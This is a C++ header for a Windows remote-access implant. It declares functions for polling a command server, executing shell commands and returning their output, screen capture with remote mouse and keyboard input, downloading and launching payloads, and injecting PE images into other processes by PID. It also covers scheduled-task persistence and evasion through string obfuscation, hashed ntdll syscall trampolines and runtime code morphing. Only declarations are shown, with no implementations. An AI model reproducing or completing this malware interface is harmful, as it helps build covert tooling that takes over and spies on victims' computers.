#pragma once

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <winhttp.h>

#include <cstddef>
#include <cstdint>
#include <cstdio>
#include <string>
#include <vector>

struct StrOut {
    std::string s;
    StrOut& operator<<(const std::string& v) {
        s += v;
        return *this;
    }
    StrOut& operator<<(const char* v) {
        if (v) {
            s += v;
        }
        return *this;
    }
    StrOut& operator<<(char v) {
        s.push_back(v);
        return *this;
    }
    StrOut& operator<<(int v) {
        char b[24];
        std::snprintf(b, sizeof(b), "%d", v);
        s += b;
        return *this;
    }
    StrOut& operator<<(unsigned v) {
        char b[24];
        std::snprintf(b, sizeof(b), "%u", v);
        s += b;
        return *this;
    }
    StrOut& operator<<(long v) {
        char b[28];
        std::snprintf(b, sizeof(b), "%ld", v);
        s += b;
        return *this;
    }
    StrOut& operator<<(unsigned long v) {
        char b[28];
        std::snprintf(b, sizeof(b), "%lu", v);
        s += b;
        return *this;
    }
    StrOut& operator<<(long long v) {
        char b[32];
        std::snprintf(b, sizeof(b), "%lld", v);
        s += b;
        return *this;
    }
    StrOut& operator<<(unsigned long long v) {
        char b[32];
        std::snprintf(b, sizeof(b), "%llu", v);
        s += b;
        return *this;
    }
    std::string str() const {
        return s;
    }
    size_t size() const {
        return s.size();
    }
};

#pragma comment(lib, "winhttp.lib")

#if __has_include("obf.h")
#include "obf.h"
#endif
#ifndef OBFS
#define OBFS(s) std::string(s)
#endif
#ifndef OBFSW
#define OBFSW(s) std::wstring(s)
#endif

struct AgentConfig {
    std::wstring sync_url;
    DWORD poll_ms = 2000;
    DWORD poll_ms_base = 0;
    size_t max_output = 80000;
    std::string agent_id;
    std::string build_tag;
    std::string morph_seed;
    bool obfuscate = false;
    bool runtime_morph = false;
    bool autostart = false;
    bool selftest = false;
};

struct PollResult {
    std::string agent_id;
    std::string job_id;
    std::string command;
    std::string rd_input;
    std::string persist_task;
    std::string persist_file;
    int persist_want = 0;
    int rd_watch = 0;
    bool ok = false;
};

bool agent_load_config(int argc, wchar_t** argv, AgentConfig& cfg);
int agent_run(const AgentConfig& cfg);

bool http_post_form(const std::wstring& url, const std::string& body, std::string& response);
bool http_post_raw(const std::wstring& url, const wchar_t* content_type, const std::string& body, std::string& response);
bool agent_poll(const AgentConfig& cfg, PollResult& out);
bool agent_send_output(const AgentConfig& cfg, const std::string& job_id, const std::string& output);
bool agent_send_frame(const AgentConfig& cfg, const std::string& jpeg, int w, int h, int sw, int sh);
void agent_heartbeat_bind(const AgentConfig* cfg);
bool agent_heartbeat(const AgentConfig& cfg);
void agent_heartbeat_tick();

std::string dispatch_command(const std::string& command, size_t max_output);
std::string exec_shell_command(const std::string& command, size_t max_output);
std::string fs_list_json(const std::string& path_utf8, size_t max_output);
std::string rd_frame_json(size_t max_output);
bool rd_capture_jpeg(int quality_level, std::string& jpeg, int& w, int& h, int& sw, int& sh);
void rd_apply_input(const std::string& packed);
std::string rd_click(int x, int y, int button);
std::string rd_key(int vk, bool down);

std::string get_hostname_ascii();
std::string get_username_ascii();
std::string get_os_label();
std::string get_machine_guid();
void agent_id_ensure(AgentConfig& cfg);
void agent_id_remember(const AgentConfig& cfg);
bool http_get_bin(const std::wstring& url, std::string& bin);
bool http_get_bin_max(const std::wstring& url, std::string& bin, size_t max_bytes);
bool http_download_file(const std::wstring& url, const std::wstring& dest_path);
bool native_exec_detach(const std::wstring& exe_path, const std::wstring& args = std::wstring());
DWORD agent_host_pid();
void agent_detach_shell();
std::string map_pe_image(unsigned pid, const uint8_t* raw, size_t rawn);
std::string inject_from_url(const std::string& op, unsigned pid, const std::string& url);
std::string smap_run(const AgentConfig& cfg, const std::string& job_id, const std::string& url = "");
bool agent_fetch_pe(const std::string& url, std::string& bin, std::string& err);
bool sys_write_file(const char* path, const void* data, size_t len);
std::string current_directory_utf8();
bool set_current_directory_utf8(const std::string& path);

std::string wide_to_utf8(const std::wstring& ws);
std::wstring utf8_to_wide(const std::string& s);
std::string json_escape(const std::string& s);
std::string url_encode_form(const std::string& value);
std::string json_get_string(const std::string& json, const char* key);
int json_get_int(const std::string& json, const char* key, int fallback = 0);
bool parse_http_url(const std::wstring& url, bool& https, std::wstring& host, INTERNET_PORT& port, std::wstring& path);

enum AgentHiddenId : int {
    AGENT_HID_SYNC = 0,
    AGENT_HID_UA = 1,
    AGENT_HID_FORM = 2,
    AGENT_HID_POST = 3,
    AGENT_HID_SCH1 = 4,
    AGENT_HID_SCH2 = 5,
    AGENT_HID_SCH3 = 6,
    AGENT_HID_SCHD1 = 7,
    AGENT_HID_SCHD2 = 8,
    AGENT_HID_ENV_APPDATA = 9,
    AGENT_HID_CACHE_DIR = 10,
    AGENT_HID_HTTP = 11,
    AGENT_HID_HTTPS = 12,
};
std::string agent_hidden_a(int id);
std::wstring agent_hidden_w(int id);

bool agent_persist_try(const std::string& task_name, const std::string& file_token, int want);
bool agent_persist_ok(const std::string& task_name, const std::string& file_token);
bool agent_persist_remove(const std::string& task_name, const std::string& file_token);
std::string agent_self_path();
void agent_morph_runtime(AgentConfig& cfg);
int agent_morph_selftest();

bool sys_ready();
void sys_refresh();
void* sys_ntdll_fn(uint32_t hash);
void* sys_nt_tramp(void* fn);
void sys_sleep_ms(DWORD ms);
LONG sys_alloc(void** p, size_t n, ULONG prot);
LONG sys_protect(void* p, size_t n, ULONG prot, ULONG* oldp);
LONG sys_free(void* p);
unsigned sys_reloc_mix(unsigned seed);
extern "C" void agent_oep_unlock(void);
LONG sys_wait(HANDLE h, DWORD ms);
LONG sys_close(HANDLE h);
LONG sys_terminate(HANDLE h, ULONG code);
bool sys_is_dir(const char* path);
bool sys_mkdir(const char* path);
bool sys_delete_file(const char* path);
bool sys_write_file(const char* path, const void* data, size_t len);
bool sys_copy_file(const char* src, const char* dst);
unsigned sys_morph_exec(unsigned seed, unsigned tick);
unsigned sys_morph_expect(unsigned seed, unsigned tick);

extern "C" void agent_morph_junk_touch(void);
extern "C" void agent_morph_scatter(unsigned tick);
extern "C" unsigned agent_morph_mix(unsigned v);
extern "C" unsigned agent_morph_cfg(unsigned x);
extern "C" void agent_spin(unsigned count);
